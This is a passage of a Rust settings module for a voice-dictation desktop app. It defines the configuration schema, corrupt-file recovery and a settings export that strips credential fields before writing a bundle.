//! App settings (app data dir, atomic single-file JSON).

use serde::{Deserialize, Serialize};
use std::collections::BTreeMap;
use tauri::Manager;

/// Per-provider LLM endpoint/model (#135).
#[derive(Serialize, Deserialize, Clone, Default)]
pub struct PostprocessProfile {
    pub id: String,
    pub url: String,
    pub model: String,
}

/// Where a user word rule came from (#393): typed by hand, captured by the
/// voice wizard, or learned from the user's own corrections.
#[derive(Serialize, Deserialize, Clone, Copy, Debug, Default, PartialEq, Eq)]
#[serde(rename_all = "snake_case")]
pub enum WordSource {
    #[default]
    Manual,
    Voice,
    Learned,
    Import,
}

/// Provenance and counters for one word rule, keyed by the rule string.
#[derive(Serialize, Deserialize, Clone, Debug, Default, PartialEq, Eq)]
pub struct WordMeta {
    #[serde(default)]
    pub source: WordSource,
    /// How often the same correction was seen (learned rules only).
    #[serde(default)]
    pub count: u32,
    /// How often the user kept the heard words or fixed them differently.
    #[serde(default)]
    pub contradictions: u32,
    #[serde(default)]
    pub last_seen: i64,
}

impl WordMeta {
    pub fn manual() -> Self {
        Self::default()
    }
}

/// User-defined prompt library entry (#135).
#[derive(Serialize, Deserialize, Clone, Default)]
pub struct PostprocessPrompt {
    pub id: String,
    pub name: String,
    pub prompt: String,
}

/// Current settings schema. Bump it when a migration is added.
const CURRENT_SCHEMA: u32 = 6;

#[derive(Serialize, Deserialize, Clone, Default)]
pub struct Settings {
    /// Settings schema this file was written with (None = pre-versioning).
    pub schema_version: Option<u32>,
    /// Model file path to auto-load at startup.
    pub active_model: Option<String>,
    /// Custom folder for speech models (#462); None = default app data folder.
    pub models_dir: Option<String>,
    /// Preferred dictation language for model recommendations ("ru", "en", ...).
    pub model_language: Option<String>,
    /// Language passed to the ASR ("auto" = let the model/detector decide).
    pub dictation_language: Option<String>,
    /// Language detection policy: "off" | "when_needed" | "always" (#134).
    pub language_detection_policy: Option<String>,
    /// Seconds of audio used for language detection (2..30, default 5).
    pub language_detection_window_secs: Option<u32>,
    /// Preferred spoken languages, ordered; empty means unrestricted (#134).
    pub spoken_languages: Option<Vec<String>>,
    /// Chinese script for zh dictation: "simplified" | "traditional" (#134).
    pub chinese_script: Option<String>,
    /// External post-transcription command; stdin JSON, stdout replacement (#88).
    pub post_transcript_hook: Option<String>,
    /// Hook timeout in milliseconds (500..30000, default 5000).
    pub post_transcript_hook_timeout_ms: Option<u32>,
    /// Preferred capture device (None = system default).
    pub mic_device: Option<String>,
    /// Ordered fallback microphones when the preferred device is unavailable.
    pub mic_priority: Option<Vec<String>>,
    /// Channel selection for capture: Mix | Left | Right | Index(u16).
    pub channel: Option<String>,
    /// Keep the microphone stream open between sessions (#136).
    pub always_on_microphone: Option<bool>,
    /// Mute the default output while recording from the microphone (#136).
    pub mute_while_recording: Option<bool>,
    /// App names (exe fragments) whose dictations are inserted but NOT
    /// saved to history (privacy by default).
    pub private_apps: Option<Vec<String>>,
    /// Lower volume to this percent during recording (0-100, 100 = off).
    pub duck_volume: Option<u8>,
    /// Hold Space during a recording to silence the microphone.
    pub hold_space_mute: Option<bool>,
    /// Pause playing media while recording from the microphone.
    pub pause_media_while_recording: Option<bool>,
    /// Render device for the start/stop cue (None = system default) (#136).
    pub output_device: Option<String>,
    /// Extra audio captured after stop, ms (#136).
    pub extra_recording_buffer_ms: Option<u32>,
    /// Audio kept from just before the hotkey press, ms (#465, 0..=3000;
    /// default 500).
    pub pre_roll_ms: Option<u32>,
    /// Auto-stop a recording after this much silence, ms (0 = off).
    pub auto_stop_silence_ms: Option<u32>,
    /// Enable VAD segmentation/level detection (#136).
    pub vad_enabled: Option<bool>,
    /// VAD backend: "auto" | "silero" | "energy" (#136).
    pub vad_backend: Option<String>,
    /// Worker model unload timeout, seconds (#136).
    pub model_unload_timeout_secs: Option<u64>,
    /// Never unload the worker model after idle time. The next dictation
    /// then starts without a reload delay, at the cost of the model's RAM or
    /// VRAM staying reserved. Unset follows the machine's RAM (on from
    /// 8 GB). Device-local: not part of a settings bundle.
    pub model_keep_loaded: Option<bool>,
    /// Preload the active speech model in the background after app start
    /// (#482). Default true; off keeps RAM/VRAM free until the first dictation.
    pub preload_model: Option<bool>,
    /// Split long audio on VAD pauses instead of only energy (#142).
    pub long_form_chunking: Option<bool>,
    /// Audio overlap between long-form chunks, seconds 0..5 (#142).
    pub chunk_overlap_secs: Option<u32>,
    /// Show the recording island; false hides it (#136).
    pub overlay_enabled: Option<bool>,
    /// Show the tray icon; false keeps the app in window-only mode (#141).
    pub show_tray_icon: Option<bool>,
    /// Start with all windows hidden; false opens the flyout (#141).
    pub start_hidden: Option<bool>,
    /// Log level: "info" (default) or "debug" (#141).
    pub log_level: Option<String>,
    /// Recording state file for status bars: "auto", "disabled" or a path.
    pub status_file: Option<String>,
    /// Master switch for the Experimental section (#141).
    pub experimental_enabled: Option<bool>,
    /// Labs: file transcription queue (#345). Defaults to enabled.
    pub file_transcription_enabled: Option<bool>,
    /// Write the transcript as `<stem>.txt` next to the source file (#399).
    pub file_save_txt: Option<bool>,
    /// Copy the file transcript to the clipboard when the job finishes (#399).
    pub file_copy_text: Option<bool>,
    /// Experimental: label speakers in transcribed files with the local
    /// diarization model (#402). Off by default; a missing model falls back
    /// to plain text.
    pub diarize_files: Option<bool>,
    /// Keep the audio stream open briefly after a session (#141).
    pub lazy_stream_close: Option<bool>,
    /// Show tentative streaming text in the recording island (#141).
    pub stream_preview: Option<bool>,
    /// Check for updates automatically at startup (#141).
    pub update_checks_enabled: Option<bool>,
    /// Download speed limit in KB/s (#481); 0 or missing = unlimited.
    pub download_limit_kbps: Option<u32>,
    /// Show the What's New card after an update (#141).
    pub show_whats_new_on_update: Option<bool>,
    /// Include a sanitized tail of the latest app log in crash reports (#350).
    /// Off by default: logs can contain paths and user text.
    pub crash_report_log_tail: Option<bool>,
    /// Launch app at login (autostart).
    pub autostart: Option<bool>,
    /// How transcripts are inserted: "clipboard" (Ctrl+V) or "direct" (typing).
    pub paste_method: Option<String>,
    /// App opened with the transcript when pasting fails (#473): empty = off,
    /// "notepad" = the system editor, otherwise an executable path.
    pub paste_fallback_app: Option<String>,
    /// Window classes eligible for verified suffix insertion (#569). Default:
    /// Edit, RichEdit20W, RichEdit50W. Other controls keep the existing paste
    /// chain; an empty list falls back to the default.
    pub insertion_whitelist: Option<Vec<String>>,
    /// Re-read the field after a direct suffix append and stop on mismatch
    /// (#569). Default true.
    pub insertion_verify_after_write: Option<bool>,
    /// Degradation when a direct insertion cannot be verified (#569):
    /// "panel" | "clipboard" | "block". Default "clipboard".
    pub insertion_on_unverifiable: Option<String>,
    /// Capture source: "mic" or "system" (WASAPI loopback).
    pub source: Option<String>,
    /// Press the submit key after pasting (Handy's auto_submit, default off).
    pub auto_submit: Option<bool>,
    /// Insert finalized phrases while recording (streaming dictation);
    /// never presses the submit key.
    pub streaming_dictation: Option<bool>,
    /// Submit chord: "enter" or "ctrl_enter" (Handy's auto_submit_key).
    pub auto_submit_key: Option<String>,
    /// Translate dictation into English (Whisper translate task).
    pub translate_to_english: Option<bool>,
    /// Model used as the independent translator (whisper-family gguf).
    pub translate_model: Option<String>,
    /// Max history entries kept on disk (None = DEFAULT_HISTORY_LIMIT,
    /// 0 = unlimited).
    pub history_limit: Option<u32>,
    /// Delete recordings older than this many days (None = keep forever).
    pub retention_days: Option<u32>,
    /// Keep WAV recordings in History (text is always kept). Default true.
    pub save_dictation_audio: Option<bool>,
    /// Write dictation entries to History at all (text and audio). Default
    /// true; false leaves no trace of dictation in history.jsonl (#452).
    pub save_history: Option<bool>,
    /// Maximum total size of stored recordings in MB (0/unset = no cap).
    /// Never enabled implicitly for existing users (avoids silent eviction).
    pub audio_storage_limit_mb: Option<u32>,
    /// Custom vocabulary passed to the ASR model.
    pub custom_words: Option<Vec<String>>,
    /// Provenance and counters per rule in [`Settings::custom_words`]. Rules
    /// missing from the map are treated as typed by hand.
    pub custom_word_meta: Option<BTreeMap<String, WordMeta>>,
    /// Hugging Face mirror used for model downloads (#299).
    pub hf_endpoint: Option<String>,
    /// First name used by snippet variables ({{first_name}}) (#321).
    pub profile_first_name: Option<String>,
    /// The setup checklist was dismissed (#275); separate from the welcome
    /// notice so either can be dismissed on its own.
    pub setup_dismissed: Option<bool>,
    /// E-mail used by snippet variables ({{email}}) (#321).
    pub profile_email: Option<String>,
    /// Suggestion words the user dismissed on the Vocabulary page (#311).
    pub vocab_ignored: Option<Vec<String>>,
    /// Strip filler words ("э", "um"...) from transcripts.
    pub remove_fillers: Option<bool>,
    /// Extra filler words/phrases removed with the built-in list (#138).
    pub custom_filler_words: Option<Vec<String>>,
    /// Normalized edit-distance threshold for vocabulary correction (#138).
    pub word_correction_threshold: Option<f32>,
    /// Dictionary biasing strength during decoding (#358):
    /// "off" | "normal" (default) | "strong".
    pub vocabulary_bias: Option<String>,
    /// Ordered deterministic output pipeline (#359); None = default order.
    pub output_steps: Option<Vec<crate::output_pipeline::PipelineStep>>,
    /// Require a cancelable countdown before an auto-detected meeting starts
    /// (#422). Default true; false starts immediately after detection.
    pub meeting_auto_confirm: Option<bool>,
    /// Countdown seconds before an auto-detected meeting starts (#422),
    /// clamped to 1..=30, default 5.
    pub meeting_confirm_seconds: Option<u32>,
    /// Append a trailing space after each pasted transcript.
    pub trailing_space: Option<bool>,
    /// Add a final period when the last sentence has no terminal mark (#394).
    pub final_period: Option<bool>,
    /// Put every sentence on its own line (#394).
    pub sentence_newline: Option<bool>,
    /// Capitalise the first letter of every sentence (#394).
    pub auto_capitalize: Option<bool>,
    /// Replace "ё"/"Ё" with "е"/"Е" in the final text (#454).
    pub yo_to_e: Option<bool>,
    /// How numbers appear in the text (#453): "as_spoken" (default: only
    /// composite spoken numbers become digits), "digits" (every spoken
    /// number becomes digits) or "words" (digits are written out in words).
    pub number_style: Option<String>,
    /// Mask Russian swear words in the finished text (#455).
    pub profanity_filter: Option<bool>,
    /// Show a preview window with "Insert corrected / Insert original"
    /// before inserting when cleanup or AI changed the text (#459).
    pub preview_before_insert: Option<bool>,
    /// Streaming dictation opens an editable live panel instead of typing
    /// directly; manual edits are preserved by Manuscript reconciliation (#568).
    pub live_editor: Option<bool>,
    /// How many trailing spoken words anchor a revised ASR hypothesis in the
    /// live editor (1..=12, default 6) (#568).
    pub reconcile_tail_words: Option<u32>,
    /// Route dictation to the matching model by detected language.
    pub auto_route: Option<bool>,
    /// Island placement: "bottom" (default) or "top".
    pub island_position: Option<String>,
    /// Distance from the screen edge to the island, pixels (default 52).
    pub island_margin_px: Option<u32>,
    /// Island scale: "compact" (0.8x), "normal" (1x, default) or "large" (1.5x) (#401).
    pub island_scale: Option<String>,
    /// Local project context for dictation (#389): opt-in, off by default.
    pub context_enabled: Option<bool>,
    /// Explicit project roots for the local context index (#389), max 8.
    pub context_roots: Option<Vec<String>>,
    /// Prefix matched file paths with @ for IDE tools (#389).
    pub context_at_prefix: Option<bool>,
    /// Replace spoken punctuation commands ("запятая", "new line").
    pub voice_commands: Option<bool>,
    /// Spoken stop word removed from the end of the transcript ("" = off).
    pub stop_word: Option<String>,
    /// Download updates in the background and install them on the next launch.
    pub update_silent: Option<bool>,
    /// Update channel: "stable" (default) or "beta".
    pub update_channel: Option<String>,
    /// Stable per-install id for staged rollouts; never synced or exported.
    pub install_id: Option<String>,
    /// Local loopback API for agents and scripts (#298).
    pub loopback_api_enabled: Option<bool>,
    /// Loopback API port (default 47893).
    pub loopback_api_port: Option<u16>,
    /// Save loopback API audio transcriptions in History as source=api.
    /// Off by default: API callers may not expect files in the transcript list.
    pub loopback_api_save_history: Option<bool>,
    /// Expose the MCP endpoint on the loopback API (#317).
    pub mcp_enabled: Option<bool>,
    /// Allow MCP tools to start/stop dictation, not just read status.
    pub mcp_allow_control: Option<bool>,
    /// Domains granted to MCP tools without an approval prompt (#317).
    pub mcp_granted_domains: Option<Vec<String>>,
    /// MCP approval policy: "prompt" (default), "session" or "deny" (#317).
    pub mcp_approval_mode: Option<String>,
    /// Delay before sending the paste chord, ms (#43).
    pub paste_delay_ms: Option<u32>,
    /// Delay after the paste chord before restoring/submitting, ms (#143).
    pub paste_delay_after_ms: Option<u32>,
    /// Clipboard handling: "restore" previous content or "leave" transcript (#143).
    pub clipboard_handling: Option<String>,
    /// Copy the transcript to the clipboard instead of inserting it.
    pub copy_only: Option<bool>,
    /// Type terminal targets instead of pasting (#43).
    pub terminal_direct: Option<bool>,
    /// Linear input gain (#44).
    pub input_gain: Option<f32>,
    /// Tune `input_gain` automatically after each dictation (default on).
    /// Device-local: it describes this machine's microphone.
    pub input_gain_auto: Option<bool>,
    /// VAD sensitivity: "low" | "normal" | "high" (#44).
    pub vad_sensitivity: Option<String>,
    /// Active-speech duration below this is kept with a `short_utterance`
    /// warning instead of being dropped (ms, default 300).
    pub min_speech_ms: Option<u32>,
    /// Per-frame RMS energy threshold that counts as speech (default 0.01).
    pub speech_energy_threshold: Option<f32>,
    /// Play a system beep on capture start/stop (#44).
    pub audio_feedback: Option<bool>,
    /// Cue volume in percent (0..100) (#136).
    pub audio_feedback_volume: Option<u8>,
    /// Cue sound: "soft" (generated chime) or "system" (OS beep) (#136).
    pub audio_feedback_theme: Option<String>,
    /// Rejected vocabulary suggestions (#39).
    pub dismissed_words: Option<Vec<String>>,
    /// Voice-triggered assistant commands (#45 phase 3).
    pub assistant_voice_commands: Option<bool>,
    /// Assistant result delivery (#375): "auto" (default), "insert" or "panel".
    pub assistant_delivery: Option<String>,
    /// FIFO delivery queue TTL in seconds (#499): 5..600, default 60.
    pub delivery_queue_ttl_secs: Option<u32>,
    /// Translation source language ("auto" by default) (#48).
    pub translate_from: Option<String>,
    /// Translation style: "neutral" | "formal" | "informal" (#48).
    pub translate_style: Option<String>,
    /// Where the translate-selection hotkey puts its result (#458):
    /// "window" (default) or "replace".
    pub translate_selection_mode: Option<String>,
    /// Explicit consent to send dictation to a remote LLM when local MT is
    /// unavailable (#119). Off by default.
    pub allow_remote_translate_fallback: Option<bool>,
    /// Sync relay base URL (#51).
    pub sync_relay_url: Option<String>,
    /// Pairing code for LAN sync (#51).
    pub sync_code: Option<String>,
    /// Last successful sync timestamp (epoch seconds).
    pub sync_last_at: Option<String>,
    /// Timestamp of the newest accepted sync envelope (anti-replay).
    pub sync_last_envelope_ts: Option<u64>,
    /// Compute backend: "auto" | "cpu" | "vulkan" | "cuda" | "metal" (#57).
    pub compute_backend: Option<String>,
    /// Exact compute device: "<kind>|<pci-id|uuid|name>" (#139).
    pub compute_device: Option<String>,
    /// Spoken snippets (#28).
    pub snippets: Option<Vec<crate::snippets::Snippet>>,
    /// First-run onboarding completed.
    pub onboarded: Option<bool>,
    /// Last app version whose What's New was dismissed.
    pub last_seen_version: Option<String>,
    /// Target language for translation (default "en").
    pub translate_to: Option<String>,
    /// Live bilingual captions (#391): "system" (default) or "mic".
    pub live_captions_source: Option<String>,
    /// Live captions source language ("auto" or an ISO code, default "en").
    pub live_captions_from: Option<String>,
    /// Live captions translation target (default "ru").
    pub live_captions_to: Option<String>,
    /// Show the original line above the translation (default true).
    pub live_captions_show_original: Option<bool>,
    /// Overlay font size in px (12..48, default 20).
    pub live_captions_font_size: Option<u32>,
    /// Overlay background opacity in percent (20..100, default 80).
    pub live_captions_opacity: Option<u32>,
    /// Save a finished live-captions session to History (default false).
    pub live_captions_save_history: Option<bool>,
    /// LLM post-processing (#33).
    pub postprocess_enabled: Option<bool>,
    pub postprocess_url: Option<String>,
    pub postprocess_model: Option<String>,
    pub postprocess_style: Option<String>,
    pub postprocess_api_key: Option<String>,
    /// Active provider preset and per-provider URL/model overrides (#135).
    pub postprocess_provider: Option<String>,
    pub postprocess_profiles: Option<Vec<PostprocessProfile>>,
    /// User prompt library; built-in styles remain available (#135).
    pub postprocess_prompts: Option<Vec<PostprocessPrompt>>,
    /// Optional remote fallback after a transient local LLM failure (#60).
    pub llm_fallback_enabled: Option<bool>,
    pub llm_fallback_provider: Option<String>,
    pub llm_fallback_url: Option<String>,
    pub llm_fallback_model: Option<String>,
    /// Last local llama.cpp model selected in Components; used for autostart.
    pub local_llm_model: Option<String>,
    /// Master switch for on-demand AI processing (polish, commands, calc).
    pub ai_processing_enabled: Option<bool>,
    /// Sub-switch: polish every dictation with the configured model.
    pub ai_polish: Option<bool>,
    /// Sub-switch: understand leading/trailing assistant commands.
    pub ai_commands: Option<bool>,
    /// Skip LLM cleanup for short texts when the ASR model already punctuates/cases (#323).
    pub cleanup_skip_enabled: Option<bool>,
    /// Character threshold for the cleanup skip (10..2000, default 80) (#323).
    pub cleanup_skip_max_chars: Option<u32>,
    /// Keep paragraph breaks the cleanup model produced (default on).
    pub cleanup_keep_paragraphs: Option<bool>,
    /// Keep bullet lists the cleanup model produced (default on).
    pub cleanup_keep_bullets: Option<bool>,
    /// Passive learning: read the field after insertion and learn from the
    /// edits the user makes. Off until the user consents (#393).
    pub learn_from_corrections: Option<bool>,
    /// Pairs collected by passive learning with their evidence (#393).
    pub learned_fixes: Option<Vec<crate::word_learning::LearnedFix>>,
    /// Cleanup LLM budget for automatic dictation polish (#282).
    pub cleanup_budget_dictation_ms: Option<u32>,
    /// Cleanup LLM budget for explicit voice commands/styles (#282).
    pub cleanup_budget_command_ms: Option<u32>,
    /// Cleanup LLM budget for long tasks: workflows, translation, edit (#282).
    pub cleanup_budget_long_ms: Option<u32>,
    /// Warm up the built-in cleanup server while recording (#282).
    pub cleanup_warmup: Option<bool>,
    /// Voice end words per language for live streaming sessions (#348).
    pub end_words: Option<std::collections::BTreeMap<String, Vec<String>>>,
    /// Cloud-processing consent: "never" | "session" | "always".
    pub cloud_consent: Option<String>,
    /// Per-app overrides (#26).
    pub app_modes: Option<Vec<crate::app_modes::AppMode>>,
    /// Resolved per-app post-insert profile for the current target (#349).
    #[serde(skip)]
    pub post_insert: Option<crate::app_modes::PostInsert>,
    /// User-supplied GGUF models (custom download URLs).
    #[serde(default)]
    pub custom_models: Option<Vec<crate::models::CustomModel>>,
    /// UI theme: "dark" (Command Deck) or "light" (Alabaster Studio).
    pub theme: Option<String>,
    /// Interface density: "simple" (default, basic settings) or "expert".
    pub ui_mode: Option<String>,
    /// Interface language code (en, ru, de, es, fr, zh, ja); None = system.
    pub ui_language: Option<String>,
}

impl Settings {
    /// Store rules confirmed by the voice wizard (#393). A rule whose heard
    /// side already exists is replaced in place so the user's latest answer
    /// wins; the provenance becomes `voice` either way. Returns how many rules
    /// were added or updated.
    pub fn add_voice_rules(&mut self, rules: &[String]) -> usize {
        let mut changed = 0usize;
        let mut words = self.custom_words.take().unwrap_or_default();
        let meta = self.custom_word_meta.get_or_insert_with(BTreeMap::new);
        for rule in rules {
            let rule = rule.trim();
            let Some((heard, _)) = rule.split_once("=>") else {
                continue;
            };
            let heard = heard.trim();
            if heard.is_empty() {
                continue;
            }
            let existing = words.iter().position(|known| {
                known
                    .split_once("=>")
                    .map(|(left, _)| left.trim().to_lowercase() == heard.to_lowercase())
                    .unwrap_or(false)
            });
            match existing {
                Some(index) => {
                    if words[index] != rule {
                        // The heard side was re-spelled: carry its counters to
                        // the new text instead of leaving a stale provenance
                        // entry behind.
                        let previous = std::mem::replace(&mut words[index], rule.to_string());
                        if let Some(meta_old) = meta.remove(&previous) {
                            meta.insert(rule.to_string(), meta_old);
                        }
                        changed += 1;
                    }
                }
                None => {
                    words.push(rule.to_string());
                    changed += 1;
                }
            }
            let entry = meta
                .entry(rule.to_string())
                .or_insert_with(WordMeta::manual);
            entry.source = WordSource::Voice;
        }
        self.custom_words = Some(words);
        changed
    }

    /// Master switch; `postprocess_enabled` keeps older files working.
    pub fn ai_enabled(&self) -> bool {
        self.ai_processing_enabled
            .or(self.postprocess_enabled)
            .unwrap_or(false)
    }

    pub fn ai_polish_enabled(&self) -> bool {
        self.ai_enabled() && self.ai_polish.unwrap_or(true)
    }

    pub fn ai_commands_enabled(&self) -> bool {
        self.ai_enabled()
            && self
                .ai_commands
                .unwrap_or(self.assistant_voice_commands.unwrap_or(true))
    }

    pub fn vocabulary_bias_strength(&self) -> &'static str {
        normalize_vocabulary_bias(self.vocabulary_bias.as_deref())
    }

    pub fn meeting_auto_confirm_enabled(&self) -> bool {
        self.meeting_auto_confirm.unwrap_or(true)
    }

    pub fn meeting_confirm_countdown_secs(&self) -> u32 {
        self.meeting_confirm_seconds.unwrap_or(5).clamp(1, 30)
    }

    pub fn cleanup_skip_enabled(&self) -> bool {
        self.cleanup_skip_enabled.unwrap_or(true)
    }

    /// The model may split a dictation into paragraphs; the user can turn
    /// that off and get one flowing text instead.
    pub fn keep_paragraphs(&self) -> bool {
        self.cleanup_keep_paragraphs.unwrap_or(true)
    }

    /// Bullet lists are the most opinionated output of the model, so they
    /// have their own switch next to paragraphs.
    pub fn keep_bullets(&self) -> bool {
        self.cleanup_keep_bullets.unwrap_or(true)
    }

    /// Passive learning only runs after an explicit opt-in.
    pub fn learn_from_corrections(&self) -> bool {
        self.learn_from_corrections.unwrap_or(false)
    }

    pub fn cleanup_skip_max_chars(&self) -> usize {
        self.cleanup_skip_max_chars
            .unwrap_or(crate::cleanup_policy::DEFAULT_MAX_CHARS as u32)
            .clamp(10, 2000) as usize
    }

    pub fn cleanup_warmup_enabled(&self) -> bool {
        self.cleanup_warmup.unwrap_or(true)
    }

    /// Whether the active model is loaded in the background at startup (#482).
    pub fn preload_model_enabled(&self) -> bool {
        self.preload_model.unwrap_or(true)
    }

    /// Validated short-utterance policy shared by dictation and streaming.
    pub fn save_dictation_audio_enabled(&self) -> bool {
        self.save_dictation_audio.unwrap_or(true)
    }

    /// Whether dictations create History entries at all (#452).
    pub fn save_history_enabled(&self) -> bool {
        self.save_history.unwrap_or(true)
    }

    /// Normalized "number style" setting (#453).
    pub fn number_style_choice(&self) -> &'static str {
        normalize_number_style(self.number_style.as_deref())
    }

    /// Normalized translate-selection result mode (#458).
    pub fn translate_selection_mode_choice(&self) -> &'static str {
        match self.translate_selection_mode.as_deref() {
            Some("replace") => "replace",
            _ => "window",
        }
    }

    /// Normalized download limit in KB/s (#481): 0 = unlimited.
    pub fn download_limit_kbps_value(&self) -> u32 {
        normalize_download_limit(self.download_limit_kbps)
    }

    /// How much audio before the hotkey press is kept (#465), ms.
    pub fn pre_roll_ms_value(&self) -> u32 {
        self.pre_roll_ms.unwrap_or(500).min(3_000)
    }

    pub fn audio_storage_limit_bytes(&self) -> Option<u64> {
        let mb = self.audio_storage_limit_mb.unwrap_or(0);
        (mb > 0).then(|| (mb.clamp(16, 5120) as u64).saturating_mul(1024 * 1024))
    }

    pub fn utterance_policy(&self) -> vd_core::audio::utterance::UtterancePolicy {
        vd_core::audio::utterance::UtterancePolicy {
            min_speech_ms: self.min_speech_ms.unwrap_or(300).clamp(50, 2_000),
            speech_rms: self
                .speech_energy_threshold
                .filter(|value| value.is_finite())
                .map(|value| value.clamp(0.001, 0.2))
                .unwrap_or(0.01),
        }
    }
}

/// Keep end-word maps small, trimmed and unambiguous (#348).
pub(crate) fn sanitize_end_words(
    map: std::collections::BTreeMap<String, Vec<String>>,
) -> std::collections::BTreeMap<String, Vec<String>> {
    let mut merged: std::collections::BTreeMap<String, Vec<String>> =
        std::collections::BTreeMap::new();
    for (language, words) in map {
        let language = language.trim().to_ascii_lowercase();
        if language.is_empty()
            || language.len() > 8
            || !language
                .chars()
                .all(|c| c.is_ascii_alphabetic() || c == '-')
        {
            continue;
        }
        let entry = merged.entry(language).or_default();
        for word in words {
            let word = word.trim();
            let chars = word.chars().count();
            if !(2..=40).contains(&chars) {
                continue;
            }
            let duplicate = entry
                .iter()
                .any(|existing| existing.to_lowercase() == word.to_lowercase());
            if duplicate || entry.len() >= 16 {
                continue;
            }
            entry.push(word.to_string());
        }
    }
    merged
        .into_iter()
        .filter(|(_, words)| !words.is_empty())
        .take(16)
        .collect()
}

pub(crate) fn path(app: &tauri::AppHandle) -> Option<std::path::PathBuf> {
    app.path()
        .app_data_dir()
        .ok()
        .map(|d| d.join("settings.json"))
}

static SETTINGS_LOCK: std::sync::Mutex<()> = std::sync::Mutex::new(());

/// Take the settings lock even when a panic poisoned it: one failure must
/// not leave settings unreadable until the app is restarted (#719). The data
/// behind the lock is `()`, so there is no torn state to protect.
fn lock_settings() -> std::sync::MutexGuard<'static, ()> {
    SETTINGS_LOCK
        .lock()
        .unwrap_or_else(|poisoned| poisoned.into_inner())
}

/// Outcome of reading `settings.json`. `recovered` is `Some` only when the
/// file was corrupt and the original was moved to that backup: the caller
/// holds salvaged values that exist in memory alone and must write them back.
/// `stuck` is set when the corrupt original could not be moved aside: it is
/// still the file on disk and nothing may be saved over it.
struct ReadResult {
    settings: Settings,
    recovered: Option<std::path::PathBuf>,
    stuck: bool,
}

impl ReadResult {
    fn plain(settings: Settings) -> Self {
        Self {
            settings,
            recovered: None,
            stuck: false,
        }
    }
}

fn read_settings_file(p: &std::path::Path) -> Result<ReadResult, String> {
    let raw = match std::fs::read_to_string(p) {
        Ok(raw) => raw,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => {
            return Ok(ReadResult::plain(Settings::default()));
        }
        Err(e) => return Err(format!("read settings: {e}")),
    };
    match serde_json::from_str(&raw) {
        Ok(settings) => Ok(ReadResult::plain(settings)),
        Err(e) => {
            log::error!("settings: parse failed: {e}; preserving corrupt file");
            let backup = corrupt_backup_path(p);
            // Until the corrupt original is safely moved aside nothing may
            // overwrite it, not even a migration: the salvaged values then
            // stay in memory only.
            if let Err(err) = std::fs::rename(p, &backup) {
                log::warn!("settings: cannot move the corrupt file aside: {err}");
                return Ok(ReadResult {
                    settings: salvage_settings(&raw).unwrap_or_default(),
                    recovered: None,
                    stuck: true,
                });
            }
            // #267: salvage every field that still deserializes instead
            // of resetting the whole configuration.
            let settings = match salvage_settings(&raw) {
                Some(s) => {
                    log::info!("settings: salvaged values from the corrupt file");
                    s
                }
                None => Settings::default(),
            };
            Ok(ReadResult {
                settings,
                recovered: Some(backup),
                stuck: false,
            })
        }
    }
}

fn read_unlocked(app: &tauri::AppHandle) -> Result<Settings, String> {
    let Some(p) = path(app) else {
        return Ok(Settings::default());
    };
    load_settings_with(
        &p,
        |settings| write_unlocked(app, settings),
        |recovery| {
            let _ = match recovery {
                Some(backup) => crate::notices::publish(
                    app,
                    "settings.recovered",
                    "warn",
                    "The settings file was damaged — the readable values were restored. \
                     A copy of the original file was kept next to settings.json.",
                    serde_json::json!({ "backup": backup.to_string_lossy() }),
                    0,
                ),
                None => crate::notices::publish(
                    app,
                    "settings.corrupt_stuck",
                    "warn",
                    "The settings file was damaged and could not be moved aside. \
                     The readable values are restored for this session; changes will not be \
                     saved until the file can be replaced.",
                    serde_json::json!({ "path": p.to_string_lossy() }),
                    0,
                ),
            };
        },
    )
}

/// Read `settings.json` at `p`. A migrated or a salvaged file is written
/// back through `save` at once: salvaged values used to live in memory only,
/// and the next reader found no file and fell back to defaults (#657).
/// `on_recovered` receives the backup of a corrupt original, or `None` when
/// the original could not be moved aside: then nothing is saved over it. A
/// transient read error returns `Err` so the caller never writes defaults
/// over the real file.
fn load_settings_with(
    p: &std::path::Path,
    save: impl FnOnce(&Settings) -> Result<(), String>,
    on_recovered: impl FnOnce(Option<std::path::PathBuf>),
) -> Result<Settings, String> {
    let ReadResult {
        mut settings,
        recovered,
        stuck,
    } = read_settings_file(p)?;
    // Migrations run in memory even when the file cannot be replaced: an
    // older schema keeps its meaning for this session, only the write is
    // withheld while the damaged original is still in place.
    let migrated = migrate_settings(&mut settings);
    if !stuck && (migrated || recovered.is_some()) {
        if let Err(e) = save(&settings) {
            log::warn!("settings: recovery or migration save failed: {e}");
        }
    }
    if stuck {
        log::warn!("settings: file is corrupt and still in place; nothing is saved over it");
        on_recovered(None);
    } else if let Some(backup) = recovered {
        log::warn!(
            "settings: file was corrupt; values restored, original kept at {}",
            backup.display()
        );
        on_recovered(Some(backup));
    }
    Ok(settings)
}

const BUNDLE_APP: &str = "voicedeck";
const BUNDLE_VERSION: u64 = 1;
const BUNDLE_MAX_BYTES: u64 = 1 << 20;

/// Exact names of credentials. The suffix rules below cannot describe
/// them: the pairing code is what the LAN sync envelope key is derived from.
/// Values that must never leave the device in a settings bundle: credentials
/// and the per-install rollout id.
const BUNDLE_SECRET_KEYS: &[&str] = &["sync_code", "install_id"];

/// Keys whose values are credentials and must never leave the device in a
/// settings bundle. `hotkey`-style names are intentionally untouched.
fn bundle_key_is_secret(key: &str) -> bool {
    let key = key.to_ascii_lowercase();
    BUNDLE_SECRET_KEYS.contains(&key.as_str())
        || key.ends_with("api_key")
        || key.ends_with("_token")
        || key.ends_with("_secret")
        || key.ends_with("_password")
        || key.contains("api_key")
}

fn strip_secret_fields(value: &mut serde_json::Value) {
    match value {
        serde_json::Value::Object(map) => {
            map.retain(|key, _| !bundle_key_is_secret(key));
            for nested in map.values_mut() {
                strip_secret_fields(nested);
            }
        }
        serde_json::Value::Array(items) => {
            for item in items {
                strip_secret_fields(item);
            }
        }
        _ => {}
    }
}

/// Write every non-secret setting into a single JSON bundle.
pub fn export_bundle(settings: &Settings, path: &std::path::Path) -> Result<(), String> {
    let mut value =
        serde_json::to_value(settings).map_err(|e| format!("serialize settings: {e}"))?;
    strip_secret_fields(&mut value);
    if let Some(map) = value.as_object_mut() {
        // Device-local: derived from the user's private text fields.
        map.remove("learn_from_corrections");
        map.remove("learned_fixes");
    }
    let created_at = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_secs())
        .unwrap_or(0);
    let bundle = serde_json::json!({
        "app": BUNDLE_APP,
        "version": BUNDLE_VERSION,
        "created_at": created_at,
        "settings": value,
    });
    let json =
        serde_json::to_string_pretty(&bundle).map_err(|e| format!("serialize bundle: {e}"))?;
